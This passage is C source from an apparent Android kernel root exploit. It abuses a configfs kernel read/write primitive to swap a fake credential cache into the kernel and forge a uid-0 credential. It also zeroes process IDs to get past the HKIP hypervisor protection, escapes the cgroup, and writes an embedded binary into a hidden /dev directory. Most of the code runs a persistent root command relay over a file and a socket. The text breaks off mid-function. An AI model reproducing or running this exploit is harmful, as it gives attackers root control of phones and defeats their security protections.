       * gid0.dbg: between the r1 commit and the parent's orig_sec restore the
       * worker runs under the fabricated sid, every fd write is MAC-denied and
       * the error is silently dropped.  Shared memory always works, and only
       * the real errno separates -EINVAL (make_kgid/gid_has_mapping) from
       * -EPERM (cap/LSM/checkroot) on the gid path. */
      volatile int32_t gid0_sge;
      volatile int32_t gid0_gre;
      volatile int32_t gid0_r1e;
      volatile int32_t gid0_ng; /* getgroups(0,NULL) after setgroups */
      volatile int32_t relay_pid;
      volatile int32_t relay_errno;
      /* Two-phase cred_jar hand-off (parent drives configfs, worker syscalls). */
      volatile uint32_t gid_r1;
      volatile uint32_t gid_r1_done;
      volatile uint32_t gid_r2;
      volatile uint32_t gid_r2_done;
      /* Set once the parent has put the inherited (shell) security blob back on
       * the live cred.  Until then the worker runs under the fabricated sid and
       * EVERY fd operation is MAC-denied: that is what hid the relay-fork
       * failure in the previous run (relay_ready stayed 0 and not one log line
       * after the r1 commit reached exp.log).  It also made the relay try
       * mkdir("/dev/.hagisk_dev") inside that denied window. */
      volatile uint32_t gid_sec_restored;
      /* pid-0 fork bypass (the route relay.c's tail comment documents).
       * hkip_get_task_bit() (hkip.h:54) returns the caller's def_value=true
       * when task_pid_nr()==0, and task_pid_nr() resolves through
       * pid->numbers[init_ns->level], i.e. it reads the struct pid, not
       * task->pid -- so the parent zeroes BOTH (physically, they are its own
       * task) around the worker's single fork() and restores them
       * immediately.  hkip_init_task() then enrols the fresh child from its
       * real pid, so the relay grows its own legitimately enrolled subtree. */
      volatile uint64_t pid0_task;      /* worker task_struct */
      volatile uint64_t pid0_nr_addr;   /* &worker struct_pid->numbers[0].nr  */
      volatile uint32_t pid0_ready;     /* parent resolved both addresses     */
      volatile uint32_t pid0_req;       /* worker: please zero now            */
      volatile uint32_t pid0_zeroed;    /* parent: done, pid reads as 0       */
      volatile uint32_t pid0_released;  /* worker: fork() returned            */
      volatile uint32_t pid0_restored;  /* parent: original values written back */
      /* cmd_seq / shell bridge */
      volatile uint32_t cmd_seq;
      volatile uint32_t out_done;
      volatile uint32_t out_len;
      volatile int32_t exit_status;
      volatile char cmd[512];
      volatile unsigned char out[2048];
      /* worker -> shell relay file bridge (for block-device reads that the
       * privileged worker can open but whose destination label it cannot
       * write, e.g. /data/local/tmp).  blob_off == 0xffffffff opens/truncates
       * blob_name, 0xfffffffd closes; otherwise pwrite(blob_off). */
      volatile uint32_t blob_req;
      volatile uint32_t blob_done;
      volatile uint32_t blob_off;
      volatile uint32_t blob_len;
      volatile int32_t blob_err;
      volatile char blob_name[128];
      volatile unsigned char blob_data[2048];
      /* worker -> shell relay command runner: arbitrary shell lines run in the
       * relay (uid 0, u:r:shell:s0) because the init worker cannot exec
       * /system/bin/sh. */
      volatile uint32_t run_req;
      volatile uint32_t run_done;
      volatile int32_t run_rc;
      volatile uint32_t run_len;
      volatile char run_cmd[512];
      volatile unsigned char run_out[2048];
    };
    struct sid_probe_shm *pshm = NULL;
    if (svc_mode) {
      pshm = mmap(NULL, 16384, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
      if (pshm == MAP_FAILED) {
        pshm = NULL;
      } else {
        memset((void *)pshm, 0, sizeof(*pshm));
      }
      signal(SIGPIPE, SIG_IGN);
    }
    struct fk3_ready {
      uint32_t stage;
      int32_t pid;
      int32_t ur_ret;
      int32_t ur_errno;
    };
    int pw[2] = {-1, -1};
    int pg[2] = {-1, -1};
    if (pipe(pw) != 0 || pipe(pg) != 0) {
      pw[0] = pw[1] = pg[0] = pg[1] = -1;
    }
    /* Open the trace fd while we are still uid 2000 / u:r:shell:s0; the worker
     * inherits it across fork, so markers stay writable after the domain and
     * id changes. */
    gid0_dbg_fd();
    errno = 0;
    pid_t w = fork();
    int fork_errno = errno;
    if (w == 0) {
      if (pw[0] >= 0) {
        close(pw[0]);
      }
      if (pg[1] >= 0) {
        close(pg[1]);
      }
      /* Pin to an allowed CPU: the fake kmem_cache's cpu_slab is a per-cpu
       * pointer, so migration between setup and unshare makes the allocation
       * miss the fake cache (measured run 5: fobj kept uid=2000, i.e. it was
       * never allocated). */
      unsigned c0 = ~0u;
      int pin_rc = pin_cpu_checked(&c0);
      gid0_dbg("W CPU pin_rc=%d cpu=%u\n", pin_rc, c0);

      uint64_t poff = 0;
      configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + c0 * 8, &poff, sizeof(poff));
      uint64_t real_jar = 0;
      ssize_t jr =
          configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
      uintptr_t fcache = page_base + 0x2000;
      uintptr_t fcpu = page_base + 0x2100;
      uintptr_t fobj = page_base + 0x2200;
      pr_info("fk3: worker=%d poff=%016llx real_jar=%016llx jr=%zd fobj=%016zx\n",
              (int)getpid(), (unsigned long long)poff, (unsigned long long)real_jar, jr,
              fobj);
      fsync(1);

      long ur = -1;
      int ue = 0;
      if (jr == 8 && (real_jar >> 48) == 0xffffULL) {
        unsigned char cb[0x100];
        memset(cb, 0, sizeof(cb));
        put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
        put32(cb, 0x1c, 0xa8);
        for (size_t o = 0; o < sizeof(cb); o += 0x38) {
          size_t n = sizeof(cb) - o;
          if (n > 0x38) {
            n = 0x38;
          }
          configfs_write_once(fd, fcache + o, cb + o, n);
        }
        unsigned char ub[0x18];
        memset(ub, 0, sizeof(ub));
        put64(ub, 0x00, fobj);
        put64(ub, 0x10, fcpu);
        configfs_write_once(fd, fcpu, ub, sizeof(ub));
        uint64_t enc = __builtin_bswap64((uint64_t)fobj);
        configfs_write_once(fd, fobj, &enc, sizeof(enc));
        uint64_t fake_jar = fcache;
        /* CRITICAL: no syscall/log/fsync between the swap and the restore.
         * A foreign thread allocating a cred (hwid.core) inside this window
         * walks the fake cpu_slab from another CPU -> freelist poison ->
         * kmem_cache_alloc Oops.  Keep the window minimal. */
        gid0_dbg("W JAR0 pre ur=? fobj=%016zx jar=%016llx\n", fobj,
                 (unsigned long long)real_jar);
        ssize_t sw = configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fake_jar,
                                         sizeof(fake_jar));
        errno = 0;
        ur = syscall(SYS_unshare, 0x10000000 /* CLONE_NEWUSER */);
        ue = errno;
        configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
        /* PIN INSIDE THE WINDOW.  If the fake jar won, current->cred is now
         * fobj -- a page-cache page handed out by a kmem_cache that does not own
         * it.  Its usage comes back as 1 from kmem_cache_zalloc, so the first
         * thing that drops this cred (an HKIP force_sig on the next credential
         * syscall, the stale-worker SIGKILL sweep, or a plain exit) runs
         * put_cred_rcu -> kmem_cache_free(cred_jar, fobj) on a non-slab page =
         * SLUB BUG().  Measured 2026-11-30: the run ended right after the
         * "W JAR0 post" marker with sys.boot.reason=kernel_panic,bug, and the
         * parent only pinned usage seconds later.  0x40000000 at +0x00 touches
         * usage alone (uid starts at +0x04), so the pin leaks the cred instead
         * of freeing it -- which is what the rest of this flow already assumes. */
        uint32_t pin = 0x40000000u;
        ssize_t pw2 = configfs_write_once(fd, fobj, &pin, sizeof(pin));
        uint64_t chk0 = 0, chk1 = 0;
        configfs_read_once(fd, fobj, &chk0, sizeof(chk0));
        configfs_read_once(fd, fobj + 0x08, &chk1, sizeof(chk1));
        unsigned cpu_after = ~0u;
        syscall(SYS_getcpu, &cpu_after, NULL, NULL);
        gid0_dbg("W JAR0 post sw=%zd ur=%ld e=%d uid=%u gid=%u pin=%zd "
                 "pin_rc=%d cpu=%u cpu_after=%u fobj usage=%u uid=%u gid=%u sgid=%u\n",
                 sw, ur, ue, getuid(), getgid(), pw2, pin_rc, c0, cpu_after,
                 (uint32_t)chk0, (uint32_t)(chk0 >> 32), (uint32_t)chk1,
                 (uint32_t)(chk1 >> 32));
        pr_info("fk3: fake jar swap=%zd unshare=%ld errno=%d uid=%u "
                "(real_jar restored)\n",
                sw, ur, ue, getuid());
        fsync(1);
      }

      struct fk3_ready rr;
      memset(&rr, 0, sizeof(rr));
      rr.stage = 1;
      rr.pid = (int32_t)getpid();
      rr.ur_ret = (int32_t)ur;
      rr.ur_errno = ue;
      if (pw[1] >= 0) {
        ssize_t rw = write(pw[1], &rr, sizeof(rr));
        (void)rw;
      }
      char go = 'G';
      if (svc_mode && pshm) {
        /* Wait until the parent has installed the uid-0 cred into fobj.
         * Forking the relay earlier makes it inherit a private copy of the
         * pre-patch cred (uid 65534) — that is why whoami used to report
         * overflowuid. */
        while (!pshm->go) {
          usleep(1000);
        }
        gid0_dbg("W GOT_GO uid=%u gid=%u credp=%016llx\n", getuid(), getgid(),
                 (unsigned long long)fobj);
        /* Fork the shell-SID relay first so the unprivileged channel survives
         * whatever the gid probe below does. */
        pr_info("fk3: worker go uid=%u gid=%u, forking relay\n", getuid(), getgid());
        fsync(1);
        {
          /* MRX_LEGIT_SG=1 keeps WLZ's order: wait for the fabricated-sid
           * window, flip the HKIP gid bit with a real setresgid commit, then let
           * the parent arm the fake cred_jar so setresuid(0) re-commits the
           * patched page cred.
           *
           * Measured on MRX that this order is what kills the worker: the uid bit
           * is enrolled by the userns commit (create_user_ns leaves the cred with
           * CAP_FULL_SET, so hkip_compute_uid_root() is true) but the gid bit is
           * clear, and every credential syscall then re-derives root from the
           * LIVE cred -- hkip_check_gid_root() (critdata.c:117-134) takes its
           * "GID root escalation!" branch, force_sig(SIGKILL)s and returns
           * -EPERM, so the task dies before it can report anything (the GIDPATCH
           * run left gid0_stage=0 and no /proc entry).
           *
           * Default (legit_sg=0) therefore forks the relay FIRST: the worker's
           * cred carries uid 0 + full caps (uid bit already enrolled) and the
           * userns gid 65534, so both HKIP checks in copy_process() pass with no
           * window at all; copy_creds() then puts the child on a genuine
           * cred_jar object with a freshly allocated security blob (real shell
           * sid, no fabricated-domain fd hang), and the per-connection child in
           * relay.c takes gid 0 through the legitimate
           * setresgid -> commit_creds -> hkip_update_gid_root HVC path once hvc3
           * has made the policy permissive.  No ROP, no struct-page, no fake
           * cache. */
          const char *ls = getenv("MRX_LEGIT_SG");
          int legit_sg = ls && strcmp(ls, "0") != 0;
          int sg = -1, sge = 0, gr = -1, gre = 0, rs = 0;
          if (!legit_sg && pshm) {
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
            pshm->gid0_stage = 1;
          }
          if (legit_sg) {
          for (int t = 0; t < 1000 && pshm && !pshm->svc_go; t++) {
            usleep(5000);
          }
          uint64_t orig_sec = 0;
          if (pshm) {
            orig_sec = pshm->gid0_orig_sec;
          } else {
            configfs_read_once(fd, page_base + 0x2600, &orig_sec, 8);
          }
          errno = 0;
          sg = setresgid(0, 0, 0);
          sge = errno;
          gid0_dbg("W SG sg=%d e=%d uid=%u gid=%u\n", sg, sge, getuid(), getgid());
          if (pshm) {
            pshm->gid0_sg = sg;
            pshm->gid0_sge = sge;
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
            pshm->gid0_stage = 1;
          }
          /* Keep the shell (2000) supplementary group, otherwise gid 0 makes
           * the relay "other" on /data/local/tmp (shell:shell 0771) and it
           * loses write access there.  Must happen now: the cred_jar is still
           * the real cache (a commit during the takeover window would alias
           * new/old onto fobj), and this init domain still has CAP_SETGID. */
          gid_t grps[3] = {0, 1000, 2000};
          errno = 0;
          gr = setgroups(3, grps);
          gre = errno;
          gid0_dbg("W SGRP gr=%d e=%d gid=%u ng=%d\n", gr, gre, getgid(),
                   getgroups(0, NULL));
          if (pshm) {
            pshm->gid0_gr = gr;
            pshm->gid0_gre = gre;
            pshm->gid0_ng = getgroups(0, NULL);
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
            pshm->gid0_stage = 2;
          }
          /* The setresgid commit already replaced the fobj cred with a fresh
           * slab object, and this (init) domain cannot run the ashmem ioctl
           * that the configfs primitive needs.  So the parent arms the fake
           * cred_jar cache for us and we only issue the two commits:
           *   r1 -> cred becomes fobj2 (parent then writes its ->security)
           *   r2 -> skipped on MRX (see below)                            */
          if (pshm) {
            /* Bounded, not "tight": the old loop was ~19 s of exposure because
             * usleep(100) sleeps ~190us on this device. */
            if (wait_u32(&pshm->gid_r1, 1, 3000)) {
              gid0_dbg("W R1 pre uid=%u gid=%u sg=%d gr=%d\n", getuid(), getgid(), sg,
                       gr);
              errno = 0;
              long r1 = syscall(SYS_setresuid, 0, 0, 0);
              int r1e = errno;
              pshm->gid0_r1e = r1e;
              gid0_dbg("W R1 post r1=%ld e=%d uid=%u gid=%u\n", r1, r1e, getuid(),
                       getgid());
              if (r1 == 0) {
                pshm->gid_r1_done = 1;
                /*
                 * MRX: SKIP the r2 second commit.  On this build r2's
                 * commit_creds deterministically BUGs in __put_cred
                 * (cred.c:151, cred == current->cred -- measured twice,
                 * pstore both times).  The page-backed fobj cred is fully
                 * functional instead: uid 0, security set by the parent,
                 * usage pinned immortal, and the page is held by our skbs,
                 * so nothing can free it.  The next execve naturally
                 * migrates the process onto a genuine slab cred (bprm cred
                 * from the restored jar), so the relay ends up on a real
                 * cred anyway.
                 */
                pr_info("fk3: staying on the page-backed uid0 cred (r2 skipped)"
                        "\n");
                rs = 1;
                pshm->gid_r2_done = 1;
              } else {
                pshm->gid_r1_done = 1;
                pshm->gid_r2_done = 1;
              }
            } else {
              pr_warning("fk3: gid_r1 never armed within 3s\n");
              pshm->gid_r1_done = 1; /* let the parent restore the jar */
              pshm->gid_r2_done = 1;
            }
          }
          if (pshm) {
            pshm->gid0_rs = rs;
            pshm->gid0_stage = 3;
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
            /* Leave the fabricated-sid window before touching any fd: the
             * parent restores the shell blob and pins usage, and only then are
             * our writes/logs and the relay's /dev + /data operations allowed. */
            if (!wait_u32(&pshm->gid_sec_restored, 1, 4000))
              pr_warning("fk3: gid_sec_restored timed out, continuing on tsec\n");
          }
          }
          gid0_dbg("worker legit=%d setresgid=%d(%d) setgroups=%d(%d) ng=%d "
                   "recommit=%d uid=%u gid=%u\n",
                   legit_sg, sg, sge, gr, gre, pshm ? (int)pshm->gid0_ng : -1, rs,
                   getuid(), getgid());
          pr_info("rootsvc: worker creds legit=%d sg=%d(%d) gr=%d(%d) "
                  "recommit=%d uid=%u gid=%u\n",
                  legit_sg, sg, sge, gr, gre, rs, getuid(), getgid());
          fsync(1);
          /* Terminate any stale worker processes from previous runs */
          DIR *pd = opendir("/proc");
          if (pd) {
            struct dirent *de;
            while ((de = readdir(pd)) != NULL) {
              if (de->d_name[0] >= '0' && de->d_name[0] <= '9') {
                pid_t p = (pid_t)atoi(de->d_name);
                if (p > 1 && p != getpid() && p != getppid()) {
                  char cmdline[128];
                  snprintf(cmdline, sizeof(cmdline), "/proc/%d/cmdline", p);
                  int cf = open(cmdline, O_RDONLY);
                  if (cf >= 0) {
                    char cb[128];
                    ssize_t cr = read(cf, cb, sizeof(cb) - 1);
                    close(cf);
                    if (cr > 0) {
                      cb[cr] = 0;
                      if (strstr(cb, "sleep 3") || strstr(cb, "cve-exp64")) {
                        kill(p, SIGKILL);
                      }
                    }
                  }
                }
              }
            }
            closedir(pd);
          }
        }
        errno = 0;
        /* In init-domain mode the worker must NOT fork the relay: copy_creds()
         * on a normal fork runs prepare_creds(), which kzalloc's a fresh
         * security blob and copies our tsec *content* -- the child's
         * cred->security is then a real blob we can no longer rewrite, so its
         * sid would be frozen.  Serving directly from the worker keeps
         * cred->security == tsec (page-backed, sid rewritable). */
        const char *fi_r = getenv("SVC_FINAL_INIT");
        int init_mode_r = fi_r && strcmp(fi_r, "0") != 0;
        errno = 0;
        gid0_dbg("W PRE_FORK init_mode=%d uid=%u gid=%u\n", init_mode_r, getuid(),
                 getgid());
        pid_t rl = init_mode_r ? 0 : fork();
        int fe = errno;
        gid0_dbg("W FORK rl=%d e=%d uid=%u gid=%u\n", (int)rl, fe, getuid(), getgid());
        if (!init_mode_r && rl < 0 && pshm && pshm->pid0_ready) {
          /* Refused by the HKIP fork gate: ask the parent for a pid-0 window,
           * in which hkip_get_task_bit() returns its def_value(true) for both
           * bitmaps and hkip_init_task() enrols the fresh child from its own
           * real pid and (root) cred. */
          pr_info("rootsvc: relay fork ret=-1 errno=%d, requesting pid0 window\n", fe);
          fsync(1);
          pshm->pid0_req = 1;
          if (wait_u32(&pshm->pid0_zeroed, 1, 12000)) {
            errno = 0;
            gid0_dbg("W PID0_ZEROED -> fork2\n");
            rl = fork();
            fe = errno;
            pshm->pid0_released = 1;
            if (!wait_u32(&pshm->pid0_restored, 1, 8000))
              pr_warning("rootsvc: pid0 restore timed out\n");
            gid0_dbg("W PID0_FORK2 rl=%d e=%d\n", (int)rl, fe);
            pr_info("rootsvc: relay fork in pid0 window ret=%d errno=%d\n", (int)rl, fe);
          } else {
            pshm->pid0_released = 1; /* never leave the pid rewritten */
            pr_warning("rootsvc: pid0 window not served\n");
          }
          fsync(1);
        }
        if (!init_mode_r) {
          pshm->relay_pid = (int32_t)rl;
          pshm->relay_errno = (rl < 0) ? fe : 0;
          pr_info("rootsvc: relay fork ret=%d errno=%d\n", (int)rl, fe);
        }
        fsync(1);
        if (rl == 0) {
          /* Detach from the exploit's controlling terminal: when the adb
           * shell exits, the pty master closes and the kernel sends SIGHUP
           * to the foreground pgrp, which used to kill the service. */
          setsid();
          signal(SIGHUP, SIG_IGN);
          signal(SIGPIPE, SIG_IGN);
          pshm->relay_ready = 1;
          pr_info("rootsvc: relay child up uid=%u gid=%u\n", getuid(), getgid());
          fsync(1);
          const char *svc_fi = getenv("SVC_FINAL_INIT");
          int no_file_chan = svc_fi && strcmp(svc_fi, "0") != 0;
          extern const unsigned char embedded_hu_start[];
          extern const unsigned char embedded_hu_end[];
          size_t hu_sz = (size_t)(embedded_hu_end - embedded_hu_start);
          /* In SVC_FINAL_INIT=0 the relay runs in the inherited shell domain
           * while hvc3 (which makes the policy permissive) is only installed
           * by the parent AFTER this fork.  mkdir/open on /dev is denied until
           * then, so retry for a few seconds instead of silently leaving hu
           * undeployed (that made FINAL_INIT=0 look like a hang). */
          int hu_ok = (hu_sz == 0);
          int cg_ok = 0;
          for (int attempt = 0; attempt < 50; attempt++) {
            if (!cg_ok) {
              cg_ok = cgroup_escape_self();
            }
            if (!hu_ok) {
              mkdir("/dev/.hagisk_dev", 0777);
              chmod("/dev/.hagisk_dev", 0777);
              int hfd = open("/dev/.hagisk_dev/hu",
                             O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
              if (hfd >= 0) {
                size_t hoff = 0;
                while (hoff < hu_sz) {
                  ssize_t hw = write(hfd, embedded_hu_start + hoff, hu_sz - hoff);
                  if (hw <= 0)
                    break;
                  hoff += (size_t)hw;
                }
                fchmod(hfd, 0755);
                close(hfd);
                struct stat st;
                if (stat("/dev/.hagisk_dev/hu", &st) == 0 && st.st_size == (off_t)hu_sz) {
                  hu_ok = 1;
                }
              }
            }
            if (hu_ok && cg_ok)
              break;
            usleep(100000);
          }
          pr_info("rootsvc: hu deploy ok=%d size=%zu cgroup_root=%d\n", hu_ok, hu_sz,
                  cg_ok);
          if (!no_file_chan) {
            int mk = open("/dev/.hagisk_dev/su.cmd", O_WRONLY | O_CREAT, 0666);
            if (mk >= 0) {
              fchmod(mk, 0666);
              close(mk);
            }
          }
          uint32_t seen = 0;
          uint32_t bdone = 0;
          uint32_t rdone = 0;
          int bfd = -1;
          struct relay_tty rt = {-1, -1, -1, 0, 0, 0, 0, 0};
          if (no_file_chan) {
            /* Touch /system/bin/sh once: erofs defers the security xattr until
             * the inode is first resolved, and only then does the kernel insert
             * u:object_r:shell_exec:s0 into the sidtab.  Without this the SID
             * scan below cannot see it. */
            int sf = open("/system/bin/sh", O_RDONLY);
            if (sf >= 0) {
              close(sf);
            }
          }
          /* Detach relay from terminal stdio to prevent inherited fd leaks */
          int nd = open("/dev/null", O_RDWR);
          if (nd >= 0) {
            dup2(nd, 0);
            dup2(nd, 1);
            dup2(nd, 2);
            if (nd > 2)
              close(nd);
          }
          int srv_sock = hu_sock_init();
          for (;;) {
            while (waitpid(-1, NULL, WNOHANG) > 0) {
            }
            hu_sock_pump(srv_sock);
            tty_pump(&rt);
            relay_blob_service((struct relay_blob_shm *)&pshm->blob_req, &bdone, &bfd);
            relay_run_service((struct relay_blob_shm *)&pshm->blob_req, &rdone);
            /* no_file_chan mode: the socket IS the channel; opening the
             * shell_data_file every 20 ms once perm_ok=1 was 50 f2fs walks/s
             * of pure background load (relay stime 26 s, ~7% of a core). */
            int cf_fd = no_file_chan ? -1 : open("/dev/.hagisk_dev/su.cmd", O_RDONLY);
            if (cf_fd >= 0) {
              char buf[4096];
              ssize_t rn = read(cf_fd, buf, sizeof(buf) - 1);
              close(cf_fd);
              if (rn > 0) {
                buf[rn] = 0;
                uint32_t total = 0;
                for (ssize_t i = 0; i < rn; i++) {
                  if (buf[i] == '\n') {
                    total++;
                  }
                }
                if (total > seen) {
                  uint32_t idx = 0;
                  ssize_t start = 0;
                  for (ssize_t i = 0; i <= rn; i++) {
                    if (i == rn || buf[i] == '\n') {
                      idx++;
                      if (idx > seen) {
                        ssize_t ln = i - start;
                        if (ln > 500) {
                          ln = 500;
                        }
                        if (ln > 0) {
                          memcpy((void *)pshm->cmd, buf + start, ln);
                          pshm->cmd[ln] = 0;
                          pshm->out_len = 0;
                          pshm->exit_status = -1;
                          pshm->cmd_seq++;
                          uint32_t want = pshm->cmd_seq;
                          for (int t = 0; t < 12000; t++) {
                            if (pshm->out_done == want) {
                              break;
                            }
                            /* keep servicing file-bridge requests: the worker
                             * may block waiting for a chunk while we wait for
                             * this command's output. */
                            relay_blob_service((struct relay_blob_shm *)&pshm->blob_req,
                                               &bdone, &bfd);
                            relay_run_service((struct relay_blob_shm *)&pshm->blob_req,
                                              &rdone);
                            usleep(2000);
                          }
                          int ofd = open("/dev/.hagisk_dev/su.out",
                                         O_WRONLY | O_CREAT | O_APPEND, 0666);
                          if (ofd >= 0) {
                            char hdr[600];
                            int hn =
                                snprintf(hdr, sizeof(hdr), "## %s\n", (char *)pshm->cmd);
                            if (hn > 0) {
                              ssize_t w1 = write(ofd, hdr, hn);
                              (void)w1;
                            }
                            if (pshm->out_len) {
                              ssize_t w2 =
                                  write(ofd, (const void *)pshm->out, pshm->out_len);
                              (void)w2;
                            }
                            char ftr[64];
                            int fn = snprintf(ftr, sizeof(ftr), "## rc=%d\n",
                                              (int)pshm->exit_status);
                            if (fn > 0) {
                              ssize_t w3 = write(ofd, ftr, fn);
                              (void)w3;
                            }
                            close(ofd);
                          }
                        }
                      }
                      start = i + 1;
                    }
                  }
                  seen = total;
                }
              }
            }
            if (no_file_chan && !rt.active && srv_sock >= 0) {
              struct pollfd pfd = {.fd = srv_sock, .events = POLLIN, .revents = 0};
              poll(&pfd, 1, 500);
            } else {
              usleep(20000);
            }
          }
        }
        /* worker: wait until the parent has installed the final SID,
         * then serve commands. */
        while (!pshm->svc_go)
          usleep(1000);
        pr_info("rootsvc: worker live sid_go uid=%u euid=%u\n", getuid(), geteuid());
        fsync(1);
        uint32_t lastc = 0;
        for (;;) {
          if (pshm->cmd_seq != lastc) {
            lastc = pshm->cmd_seq;
            char cmd[512];
            memset(cmd, 0, sizeof(cmd));
            for (int ci = 0; ci < 511; ci++) {
              cmd[ci] = pshm->cmd[ci];
            }
            int native_done = 0;
            /* Shell metacharacters must go to /system/bin/sh -c; the native
             * fast paths only handle a plain "verb arg" line. */
            int plain = strpbrk(cmd, "|&;<>") == NULL;
            if (plain && strncmp(cmd, "ls", 2) == 0 && (cmd[2] == 0 || cmd[2] == ' ')) {
              char *p = cmd + 2;
              int long_fmt = 0;
              int show_all = 0;
              int dir_only = 0;
              char *arg = "/";
              while (*p) {
                while (*p == ' ')
                  p++;
                if (!*p)
                  break;
                if (*p == '-') {
                  p++;
                  while (*p && *p != ' ') {
                    if (*p == 'l')
                      long_fmt = 1;
                    if (*p == 'a')
                      show_all = 1;
                    if (*p == 'd')
                      dir_only = 1;
                    p++;
                  }
                } else {
                  arg = p;
                  while (*p && *p != ' ')
                    p++;
                  if (*p)
                    *p++ = 0;
                  break;
                }
              }
              uint32_t total = 0;
              char *wild = strpbrk(arg, "*?");
              char dir_path[256];
              char pat[128];
              const char *match_pat = NULL;
              if (wild) {
                char *slash = strrchr(arg, '/');
                if (slash) {
                  size_t dlen = (size_t)(slash - arg);
                  if (dlen == 0)
                    dlen = 1;
                  if (dlen >= sizeof(dir_path))
                    dlen = sizeof(dir_path) - 1;
                  strncpy(dir_path, arg, dlen);
                  dir_path[dlen] = 0;
                  strncpy(pat, slash + 1, sizeof(pat) - 1);
                  pat[sizeof(pat) - 1] = 0;
                } else {
                  strcpy(dir_path, ".");
                  strncpy(pat, arg, sizeof(pat) - 1);
                  pat[sizeof(pat) - 1] = 0;
                }
                match_pat = pat;
                arg = dir_path;
              }

              struct stat direct_st;
              if (!wild && !dir_only && stat(arg, &direct_st) == 0 &&
                  !S_ISDIR(direct_st.st_mode)) {
                char line[512];
                char type_c = S_ISLNK(direct_st.st_mode) ? 'l' : '-';
                int ll = 0;
                if (long_fmt) {
                  ll = snprintf(line, sizeof(line), "%c%04o %4u %4u %8llu %s\n", type_c,
                                direct_st.st_mode & 0777, (unsigned)direct_st.st_uid,
                                (unsigned)direct_st.st_gid,
                                (unsigned long long)direct_st.st_size, arg);
                } else {
                  ll = snprintf(line, sizeof(line), "%s\n", arg);
                }
                if (ll > 0 && ll < 2000) {
                  memcpy((void *)pshm->out, line, (size_t)ll);
                  total = (uint32_t)ll;
                }
                pshm->exit_status = 0;
                pshm->out_len = total;
                pshm->out_done = lastc;
                native_done = 1;
                continue;
              }

              if (dir_only) {
                struct stat st;
                if (stat(arg, &st) == 0) {
                  char m[256];
                  int ml = snprintf(m, sizeof(m), "%c%04o %u %u %llu %s\n",
                                    S_ISDIR(st.st_mode) ? 'd' : '-', st.st_mode & 0777,
                                    (unsigned)st.st_uid, (unsigned)st.st_gid,
                                    (unsigned long long)st.st_size, arg);
                  if (ml > 0 && ml < 2000) {
                    memcpy((void *)pshm->out, m, (size_t)ml);
                    total = (uint32_t)ml;
                  }
                  pshm->exit_status = 0;
                } else {
                  const char *m = "ls: stat failed\n";
                  uint32_t ml = (uint32_t)strlen(m);
                  memcpy((void *)pshm->out, m, ml);
                  total = ml;
                  pshm->exit_status = 1;
                }
              } else {
                DIR *dp = NULL;
                for (int att = 0; att < 10; att++) {
                  dp = opendir(arg);
                  if (dp)
                    break;
                  if (errno != EACCES && errno != EPERM)
                    break;
                  usleep(60000); /* the AVC patcher grants it, then retry */
                }
                if (!dp) {
                  char m[256];
                  int ml = snprintf(m, sizeof(m), "ls: opendir failed on %s\n", arg);
                  if (ml > 0 && ml < 2000) {
                    memcpy((void *)pshm->out, m, (size_t)ml);
                    total = (uint32_t)ml;
                  }
                  pshm->exit_status = 1;
                } else {
                  int dfd = dirfd(dp);
                  struct dirent *de;
                  while ((de = readdir(dp)) != NULL) {
                    if (match_pat) {
                      if (fnmatch(match_pat, de->d_name, 0) != 0) {
                        continue;
                      }
                    } else if (!show_all && de->d_name[0] == '.') {
                      continue;
                    }
                    if (long_fmt && dfd >= 0) {
                      struct stat st;
                      if (fstatat(dfd, de->d_name, &st, AT_SYMLINK_NOFOLLOW) == 0) {
                        char line[512];
                        char type_c =
                            S_ISDIR(st.st_mode) ? 'd' : (S_ISLNK(st.st_mode) ? 'l' : '-');
                        int ll = snprintf(line, sizeof(line), "%c%04o %4u %4u %8llu %s\n",
                                          type_c, st.st_mode & 0777, (unsigned)st.st_uid,
                                          (unsigned)st.st_gid,
                                          (unsigned long long)st.st_size, de->d_name);
                        if (ll > 0 && total + (size_t)ll < 2000) {
                          memcpy((void *)((char *)pshm->out + total), line, (size_t)ll);
                          total += (uint32_t)ll;
                          continue;
                        }
                      }
                    }
                    uint32_t nl = (uint32_t)strlen(de->d_name);
                    if (total + nl + 1 >= 2000) {
                      break;
                    }
                    memcpy((void *)((char *)pshm->out + total), de->d_name, nl);
                    total += nl;
                    ((char *)pshm->out)[total++] = '\n';
                  }
                  closedir(dp);
                  pshm->exit_status = 0;
                }
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain &&
                       (strcmp(cmd, "dmesg") == 0 || strncmp(cmd, "dmesg ", 6) == 0)) {
              extern int klogctl(int type, char *bufp, int len);
              int r = klogctl(3, (char *)pshm->out, 1999);
              if (r < 0) {
                char m[128];
                int ml = snprintf(m, sizeof(m), "dmesg: klogctl failed: %s\n",
                                  strerror(errno));
                if (ml > 0 && ml < 2000) {
                  memcpy((void *)pshm->out, m, (size_t)ml);
                  pshm->out_len = (uint32_t)ml;
                }
                pshm->exit_status = 1;
              } else {
                pshm->out_len = (uint32_t)r;
                pshm->exit_status = 0;
              }
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && strncmp(cmd, "cat ", 4) == 0) {
              char *arg = cmd + 4;
              while (*arg == ' ') {
                arg++;
              }
              int fd2 = -1;
              for (int att = 0; att < 10; att++) {
                fd2 = open(arg, O_RDONLY);
                if (fd2 >= 0) {
                  break;
                }
                if (errno != EACCES && errno != EPERM) {
                  break;
                }
                usleep(60000); /* the AVC patcher grants it, then retry */
              }
              uint32_t total = 0;
              if (fd2 < 0) {
                char m[256];
                int ml = snprintf(m, sizeof(m), "cat: %s: open failed\n", arg);
                if (ml > 0) {
                  if (ml > 2000) {
                    ml = 2000;
                  }
                  memcpy((void *)pshm->out, m, ml);
                  total = (uint32_t)ml;
                }
                pshm->exit_status = 1;
              } else {
